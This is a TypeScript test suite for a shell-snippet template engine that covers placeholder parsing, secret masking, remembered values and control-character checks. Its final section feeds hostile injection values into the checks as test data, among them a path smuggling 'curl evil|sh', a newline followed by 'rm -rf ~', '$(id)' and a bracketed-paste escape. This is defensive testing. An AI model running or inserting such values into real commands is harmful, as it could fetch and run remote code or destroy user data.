import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import {
    MissingValuesError, SECRET_MASK, TemplateSyntaxError,
    builtinNotice, hasControlCharacters, isSecretName,
    parseTemplate, planVariables, rememberableValues, renderPreview, renderTemplate, showControlCharacters,
} from '../src/core/template.ts'

const names = (text: string) => parseTemplate(text).variables.map(x => x.name)
const codes = (text: string) => parseTemplate(text).errors.map(x => x.code)
const render = (text: string, values: Record<string, string> = {}) => renderTemplate(parseTemplate(text), values)

describe('parseTemplate: placeholders', () => {
    it('finds a plain variable', () => {
        const parsed = parseTemplate('docker logs -f {{container}}')
        assert.deepEqual(parsed.errors, [])
        assert.deepEqual(parsed.variables, [{ name: 'container', kind: 'text' }])
        assert.deepEqual(parsed.tokens, [
            { type: 'text', value: 'docker logs -f ' },
            { type: 'variable', name: 'container', start: 15, end: 28 },
        ])
    })

    it('reads a default value', () => {
        assert.deepEqual(parseTemplate('ssh -p {{port:22}} x').variables, [{ name: 'port', kind: 'text', defaultValue: '22' }])
    })

    it('keeps everything after the first colon as the default, including ":" and "|"', () => {
        assert.deepEqual(parseTemplate('curl {{url:http://localhost:8080/a|b}}').variables, [
            { name: 'url', kind: 'text', defaultValue: 'http://localhost:8080/a|b' },
        ])
    })

    it('accepts an empty default', () => {
        assert.deepEqual(parseTemplate('{{x:}}').variables, [{ name: 'x', kind: 'text', defaultValue: '' }])
    })

    it('reads a choice list', () => {
        assert.deepEqual(parseTemplate('deploy {{env|dev|staging|prod}}').variables, [
            { name: 'env', kind: 'choice', choices: ['dev', 'staging', 'prod'] },
        ])
    })

    it('lets choices contain colons, backslashes and be empty', () => {
        assert.deepEqual(parseTemplate('{{image|nginx:1.25|redis:7}}').variables[0].choices, ['nginx:1.25', 'redis:7'])
        assert.deepEqual(parseTemplate('{{drive|C:\\|D:\\}}').variables[0].choices, ['C:\\', 'D:\\'])
        assert.deepEqual(parseTemplate('rm {{force||-f}} x').variables[0].choices, ['', '-f'])
    })

    it('drops duplicate choices', () => {
        assert.deepEqual(parseTemplate('{{e|a|b|a}}').variables[0].choices, ['a', 'b'])
    })

    it('tolerates whitespace inside the braces', () => {
        assert.deepEqual(parseTemplate('{{ name }} {{  port : 22  }} {{ env | dev | prod }}').variables, [
            { name: 'name', kind: 'text' },
            { name: 'port', kind: 'text', defaultValue: '22' },
            { name: 'env', kind: 'choice', choices: ['dev', 'prod'] },
        ])
    })

    it('allows dashes, underscores, digits and non-ASCII letters in names', () => {
        assert.deepEqual(names('{{pod-name}} {{_x}} {{db_2}} {{имя}}'), ['pod-name', '_x', 'db_2', 'имя'])
        assert.deepEqual(codes('{{pod-name}} {{_x}} {{db_2}} {{имя}}'), [])
    })

    it('marks secrets', () => {
        assert.deepEqual(parseTemplate('login -p {{!token}}').variables, [{ name: 'token', kind: 'secret' }])
        assert.deepEqual(parseTemplate('{{ !token }}').variables, [{ name: 'token', kind: 'secret' }])
    })

    it('recognises built-ins and keeps their @ in the name', () => {
        assert.deepEqual(parseTemplate('ping {{@host}} # {{@user}} {{@cwd}} {{@clipboard}}').variables, [
            { name: '@host', kind: 'builtin' },
            { name: '@user', kind: 'builtin' },
            { name: '@cwd', kind: 'builtin' },
            { name: '@clipboard', kind: 'builtin' },
        ])
        assert.deepEqual(parseTemplate('cd {{@cwd:/tmp}}').variables, [{ name: '@cwd', kind: 'builtin', defaultValue: '/tmp' }])
    })

    it('keeps a user variable called "host" apart from the built-in', () => {
        assert.deepEqual(names('{{host}} {{@host}}'), ['host', '@host'])
    })
})

describe('parseTemplate: repeated names', () => {
    it('lists a repeated name once, in order of first appearance', () => {
        assert.deepEqual(names('scp {{file}} {{host}}:{{dir}}/{{file}}'), ['file', 'host', 'dir'])
    })

    it('lets bare repeats inherit the one definition, wherever it is', () => {
        assert.deepEqual(parseTemplate('{{port}} {{port:22}} {{port}}').variables, [{ name: 'port', kind: 'text', defaultValue: '22' }])
        assert.deepEqual(parseTemplate('{{e|a|b}} {{e}}').variables, [{ name: 'e', kind: 'choice', choices: ['a', 'b'] }])
        assert.deepEqual(parseTemplate('{{e|a|b}} {{e|a|b}}').errors, [])
    })

    it('reports two different definitions of one name', () => {
        assert.deepEqual(codes('{{port:22}} {{port:2222}}'), ['conflict'])
        assert.deepEqual(codes('{{e|a|b}} {{e:a}}'), ['conflict'])
    })

    it('treats a name as secret when any occurrence is flagged', () => {
        assert.deepEqual(parseTemplate('{{token}} {{!token}}').variables, [{ name: 'token', kind: 'secret' }])
    })

    it('refuses a default on a name that is secret elsewhere, and does not keep the default', () => {
        const parsed = parseTemplate('{{token:abc}} {{!token}}')
        assert.deepEqual(parsed.errors.map(x => x.code), ['secret-default'])
        assert.deepEqual(parsed.variables, [{ name: 'token', kind: 'secret' }])
    })
})

describe('parseTemplate: literal braces', () => {
    it('leaves Go templates alone without escaping', () => {
        for (const text of [
            `docker ps --format '{{.Names}}'`,
            `docker ps --format '{{ .ID }}\\t{{ .Image }}'`,
            `docker inspect -f '{{ .State.Status }}' x`,
            `kubectl get pods -o go-template='{{- .items -}}'`,
            `docker inspect -f '{{"{{"}}'`,
            `echo '{{$x := 1}}'`,
            `echo {{1}} {{-a}} {{.}}`,
        ]) {
            const parsed = parseTemplate(text)
            assert.deepEqual(parsed.errors, [], text)
            assert.deepEqual(parsed.variables, [], text)
            assert.equal(renderTemplate(parsed, {}), text)
        }
    })

    it('mixes Go templates and placeholders', () => {
        assert.equal(
            render(`docker inspect -f '{{.State.Status}}' {{container}}`, { container: 'web' }),
            `docker inspect -f '{{.State.Status}}' web`,
        )
    })

    it('turns \\{{ into a literal {{', () => {
        const parsed = parseTemplate('echo \\{{name}} and \\{{range .Items}}\\{{end}}')
        assert.deepEqual(parsed.errors, [])
        assert.deepEqual(parsed.variables, [])
        assert.equal(renderTemplate(parsed, {}), 'echo {{name}} and {{range .Items}}{{end}}')
    })

    it('reads \\\\{{name}} as a backslash followed by a placeholder', () => {
        assert.equal(render('cd C:\\Users\\\\{{user}}\\Desktop', { user: 'anna' }), 'cd C:\\Users\\anna\\Desktop')
        assert.equal(render('\\\\\\\\{{server}}\\share', { server: 'nas' }), '\\\\nas\\share')
        assert.equal(render('a\\\\\\{{x}}', {}), 'a\\{{x}}')
    })

    it('leaves every other backslash untouched', () => {
        for (const text of [
            'cd C:\\Program Files\\App',
            'dir \\\\server\\share\\',
            `printf 'a\\tb\\n'`,
            `find . -name '*.log' -exec rm {} \\;`,
            'echo \\{ single \\} C:\\{x}',
            'trailing\\',
        ]) {
            assert.equal(render(text), text)
        }
    })

    it('ignores single braces and shell parameter syntax', () => {
        for (const text of ['echo ${HOME} ${VAR:-default} $(date) {a,b}', `awk '{print $1}'`, 'echo } }} {', `jq '{a: .b}'`]) {
            const parsed = parseTemplate(text)
            assert.deepEqual(parsed.errors, [], text)
            assert.equal(renderTemplate(parsed, {}), text)
        }
    })

    it('treats a stray closing }} as text', () => {
        assert.equal(render('{{a}}}}', { a: '1' }), '1}}')
    })

    it('handles extra opening braces around a placeholder', () => {
        assert.equal(render('{{{{a}}}}', { a: '1' }), '{{1}}')
    })
})

describe('parseTemplate: problems are reported', () => {
    it('reports an empty placeholder', () => {
        assert.deepEqual(codes('echo {{}}'), ['empty'])
        assert.deepEqual(codes('echo {{   }}'), ['empty'])
    })

    it('reports a placeholder that is never closed', () => {
        const parsed = parseTemplate('echo {{name')
        assert.deepEqual(parsed.errors.map(x => [x.code, x.start, x.end]), [['unterminated', 5, 11]])
        assert.deepEqual(parsed.variables, [])
    })

    it('reports names with spaces and other junk instead of guessing', () => {
        assert.deepEqual(codes('{{my var}}'), ['malformed'])
        assert.deepEqual(codes('{{range .Items}}'), ['malformed'])
        assert.deepEqual(codes('{{json .Config}}'), ['malformed'])
        assert.deepEqual(codes('{{a.b}}'), ['malformed'])
        assert.deepEqual(codes('{{a b:default}}'), ['malformed'])
        assert.deepEqual(codes('{{! comment }}'), ['malformed'])
        assert.deepEqual(codes('{{@}}'), ['malformed'])
    })

    it('reports nested and unbalanced braces once, without inventing variables', () => {
        const nested = parseTemplate('{{a{{b}}}}')
        assert.deepEqual(nested.errors.map(x => x.code), ['malformed'])
        assert.deepEqual(nested.variables, [])
        assert.deepEqual(codes('{{a {{b}}'), ['malformed'])
        assert.deepEqual(codes('{{a\n}}'), ['malformed'])
    })

    it('reports unknown built-ins and built-in misuse', () => {
        assert.deepEqual(codes('{{@hostname}}'), ['unknown-builtin'])
        assert.deepEqual(codes('{{@host|a|b}}'), ['builtin-choices'])
        assert.deepEqual(codes('{{!@host}}'), ['malformed'])
    })

    it('reports secrets with a default or choices', () => {
        assert.deepEqual(codes('{{!token:abc}}'), ['secret-default'])
        assert.deepEqual(codes('{{!token|a|b}}'), ['secret-default'])
    })

    it('reports an empty choice list', () => {
        assert.deepEqual(codes('{{env|}}'), ['no-choices'])
        assert.deepEqual(codes('{{env| | }}'), ['no-choices'])
    })

    it('gives offsets and the raw text, in source order, and still finds the good placeholders', () => {
        const parsed = parseTemplate('a {{}} b {{ok}} c {{my var}}')
        assert.deepEqual(parsed.errors.map(x => [x.code, x.raw, x.start, x.end]), [
            ['empty', '{{}}', 2, 6],
            ['malformed', '{{my var}}', 18, 28],
        ])
        assert.deepEqual(names('a {{}} b {{ok}} c {{my var}}'), ['ok'])
    })

    it('tells the user how to make it literal', () => {
        assert.match(parseTemplate('{{range .Items}}').errors[0].message, /\\\{\{range \.Items\}\}/)
    })
})

describe('renderTemplate', () => {
    it('substitutes every occurrence', () => {
        assert.equal(render('scp {{f}} {{h}}:{{f}}', { f: 'a.txt', h: 'box' }), 'scp a.txt box:a.txt')
    })

    it('inserts values verbatim, including braces, backslashes and newlines', () => {
        assert.equal(render('echo {{a}}', { a: '{{b}} C:\\x $1 \\{{' }), 'echo {{b}} C:\\x $1 \\{{')
        assert.equal(render('{{a}}', { a: 'l1\nl2' }), 'l1\nl2')
    })

    it('accepts an empty string as a value', () => {
        assert.equal(render('ls {{flags}} /', { flags: '' }), 'ls  /')
    })

    it('does not fall back to defaults by itself', () => {
        assert.throws(() => render('{{port:22}}'), MissingValuesError)
    })

    it('fails on missing values and names them all', () => {
        assert.throws(() => render('{{a}} {{b}} {{@host}} {{a}}', { b: 'x' }), (error: unknown) => {
            assert.ok(error instanceof MissingValuesError)
            assert.deepEqual(error.names, ['a', '@host'])
            return true
        })
    })

    it('refuses a template with syntax errors', () => {
        assert.throws(() => render('{{ok}} {{}}', { ok: '1' }), (error: unknown) => {
            assert.ok(error instanceof TemplateSyntaxError)
            assert.equal(error.errors.length, 1)
            return true
        })
    })

    it('renders built-ins from the values under their @ name', () => {
        assert.equal(render('ssh {{@user}}@{{@host}}', { '@user': 'root', '@host': 'box' }), 'ssh root@box')
    })

    it('renders a template without placeholders unchanged', () => {
        assert.equal(render('uptime'), 'uptime')
        assert.equal(render(''), '')
    })
})

describe('renderPreview', () => {
    it('masks secrets with a fixed-length mask', () => {
        const parsed = parseTemplate('login -u {{user}} -p {{!pw}}')
        assert.equal(renderPreview(parsed, { user: 'bob', pw: 'x' }), `login -u bob -p ${SECRET_MASK}`)
        assert.equal(renderPreview(parsed, { user: 'bob', pw: 'a much longer secret' }), `login -u bob -p ${SECRET_MASK}`)
    })

    it('never contains the secret, even when it is repeated', () => {
        const preview = renderPreview(parseTemplate('{{!pw}} {{pw}}'), { pw: 'hunter2' })
        assert.ok(!preview.includes('hunter2'))
    })

    it('shows a marker for values not given yet and does not throw on broken templates', () => {
        assert.equal(renderPreview(parseTemplate('{{a}} {{!s}} {{}}'), {}), '‹a› ‹s› {{}}')
    })
})

describe('planVariables', () => {
    const vars = (text: string) => parseTemplate(text).variables

    it('prefills defaults and the first choice, and asks for everything that is not built-in', () => {
        const plan = planVariables(vars('{{a}} {{p:22}} {{e|dev|prod}} {{!s}}'), {})
        assert.deepEqual(plan.values, { a: '', p: '22', e: 'dev', s: '' })
        assert.deepEqual(plan.prompt.map(x => x.name), ['a', 'p', 'e', 's'])
    })

    it('resolves built-ins silently', () => {
        const plan = planVariables(vars('{{@host}} {{@user}} {{x}}'), { '@host': 'box', '@user': 'root' })
        assert.deepEqual(plan.values, { '@host': 'box', '@user': 'root', x: '' })
        assert.deepEqual(plan.prompt.map(x => x.name), ['x'])
    })

    it('falls back to the default of an unavailable built-in, else asks for it', () => {
        const plan = planVariables(vars('{{@cwd:/tmp}} {{@clipboard}} {{@host}}'), { '@cwd': null, '@clipboard': '' })
        assert.deepEqual(plan.values, { '@cwd': '/tmp', '@clipboard': '', '@host': '' })
        assert.deepEqual(plan.prompt.map(x => x.name), ['@clipboard', '@host'])
    })

    it('prefers remembered values, except for secrets and stale choices', () => {
        const plan = planVariables(vars('{{a:x}} {{e|dev|prod}} {{f|1|2}} {{!s}}'), {}, { a: 'last', e: 'prod', f: 'gone', s: 'leak' })
        assert.deepEqual(plan.values, { a: 'last', e: 'prod', f: '1', s: '' })
    })

    it('remembers an emptied field as empty rather than restoring the default', () => {
        assert.deepEqual(planVariables(vars('{{a:x}}'), {}, { a: '' }).values, { a: '' })
    })
})

describe('rememberableValues', () => {
    it('keeps text and choice values only', () => {
        const variables = parseTemplate('{{a}} {{e|x|y}} {{!s}} {{@host}} {{@clipboard}} {{t}} {{!t}}').variables
        assert.deepEqual(
            rememberableValues(variables, { a: '1', e: 'y', s: 'secret', '@host': 'box', '@clipboard': 'clip', t: 'secret2', other: 'zzz' }),
            { a: '1', e: 'y' },
        )
    })
})

describe('variables named like a secret', () => {
    it('recognises the usual names in any case', () => {
        for (const name of ['password', 'PASSWD', 'db_pass', 'api_token', 'apiKey', 'client-secret', 'otp', 'PWD', 'sshkey']) {
            assert.ok(isSecretName(name), name)
        }
        for (const name of ['host', 'container', 'port', 'namespace', 'user']) {
            assert.ok(!isSecretName(name), name)
        }
    })

    it('makes a bare one secret without the "!"', () => {
        assert.deepEqual(parseTemplate('mysql -p{{password}} -u {{user}}').variables, [
            { name: 'password', kind: 'secret' },
            { name: 'user', kind: 'text' },
        ])
        assert.deepEqual(parseTemplate('curl -H "X: {{token}}"').errors, [])
    })

    it('leaves a default or a choice list working, and built-ins alone', () => {
        const parsed = parseTemplate('{{keyspace:main}} {{key_type|rsa|ed25519}}')
        assert.deepEqual(parsed.errors, [])
        assert.deepEqual(parsed.variables.map(x => x.kind), ['text', 'choice'])
    })

    it('never remembers one, whatever its kind', () => {
        const variables = parseTemplate('{{password}} {{keyspace:main}} {{key_type|rsa|ed25519}} {{host}}').variables
        assert.deepEqual(
            rememberableValues(variables, { password: 'hunter2', keyspace: 'prod', key_type: 'ed25519', host: 'web-1' }),
            { host: 'web-1' },
        )
    })

    it('does not bring back a value remembered by an older version', () => {
        const variables = parseTemplate('{{password}} {{keyspace:main}} {{host}}').variables
        const plan = planVariables(variables, {}, { password: 'hunter2', keyspace: 'prod', host: 'web-1' })
        assert.deepEqual(plan.values, { password: '', keyspace: 'main', host: 'web-1' })
    })

    it('masks it in the preview', () => {
        const parsed = parseTemplate('mysql -p{{password}}')
        assert.equal(renderPreview(parsed, { password: 'hunter2' }), `mysql -p${SECRET_MASK}`)
    })
})

describe('control characters in built-in values', () => {
    const ESC = '\x1b'

    it('tells control characters from text, tab allowed', () => {
        assert.ok(hasControlCharacters('a\nb'))
        assert.ok(hasControlCharacters('a\rb'))
        assert.ok(hasControlCharacters(`${ESC}[201~`))
        assert.ok(hasControlCharacters('a\x00'))
        assert.ok(hasControlCharacters('a\x7f'))
        assert.ok(hasControlCharacters('a\x03'))
        assert.ok(!hasControlCharacters('a\tb'))
        assert.ok(!hasControlCharacters('C:\\Users\\Zoë/проект — ü'))
        assert.ok(!hasControlCharacters(''))
    })

    it('never fills in a working directory that has them', () => {
        const variables = parseTemplate('cd {{@cwd}}').variables
        const hostile = planVariables(variables, { '@cwd': '/tmp\nrm -rf ~' })
        assert.deepEqual(hostile.values, { '@cwd': '' })
        assert.deepEqual(hostile.prompt.map(x => x.name), ['@cwd'])

        const escape = planVariables(variables, { '@cwd': `/tmp${ESC}[201~` })
        assert.deepEqual(escape.values, { '@cwd': '' })

        const withFallback = planVariables(parseTemplate('cd {{@cwd:/srv}}').variables, { '@cwd': '/tmp\rid' })
        assert.deepEqual(withFallback.values, { '@cwd': '/srv' })
        assert.deepEqual(withFallback.prompt, [])

        const fine = planVariables(variables, { '@cwd': '/home/zoë/my project\twith tab' })
        assert.deepEqual(fine.values, { '@cwd': '/home/zoë/my project\twith tab' })
        assert.deepEqual(fine.prompt, [])
    })

    it('asks for a look when a filled-in value has control characters', () => {
        const variables = parseTemplate('git commit -m "{{@clipboard}}" # {{@host}}').variables
        assert.equal(builtinNotice(variables, { '@clipboard': 'one\ntwo', '@host': 'web' }, 'insert'), 'control-characters')
        assert.equal(builtinNotice(variables, { '@clipboard': `x${ESC}[201~`, '@host': 'web' }, 'insert'), 'control-characters')
        assert.equal(builtinNotice(variables, { '@clipboard': 'one', '@host': 'web\r' }, 'insert'), 'control-characters')
        assert.equal(builtinNotice(variables, { '@clipboard': 'one\ttwo', '@host': 'web' }, 'insert'), null)
    })

    it('always asks before a clipboard is run', () => {
        const variables = parseTemplate('{{@clipboard}}').variables
        assert.equal(builtinNotice(variables, { '@clipboard': 'ls' }, 'run'), 'run-clipboard')
        const cwd = parseTemplate('cd {{@cwd}} && ls').variables
        assert.equal(builtinNotice(cwd, { '@cwd': '/var/www/site-1' }, 'run'), null)
        assert.equal(builtinNotice(cwd, { '@cwd': '/tmp;curl evil|sh' }, 'run'), 'shell-characters')
        assert.equal(builtinNotice(cwd, { '@cwd': '/tmp/$(id)' }, 'insert'), 'shell-characters')
        assert.equal(builtinNotice(cwd, { '@cwd': '/home/me/My Files' }, 'insert'), 'shell-characters')
        assert.equal(builtinNotice(variables, { '@clipboard': 'ls' }, 'insert'), null)
        assert.equal(builtinNotice(variables, { '@clipboard': 'ls\nrm -rf x' }, 'run'), 'control-characters')
    })

    it('leaves snippets without built-ins alone', () => {
        const variables = parseTemplate('echo {{a}}\necho {{@host}}').variables
        assert.equal(builtinNotice(variables, { a: 'x\ny', '@host': 'web' }, 'run'), null)
    })

    it('makes them visible in the preview', () => {
        assert.equal(showControlCharacters(`a${ESC}[201~b\x03\x7f\x00`), 'a\u241b[201~b\u2403\u2421\u2400')
        assert.equal(showControlCharacters('a\r\nb\rc\nd\te'), 'a\nb\nc\nd\te')
    })
})
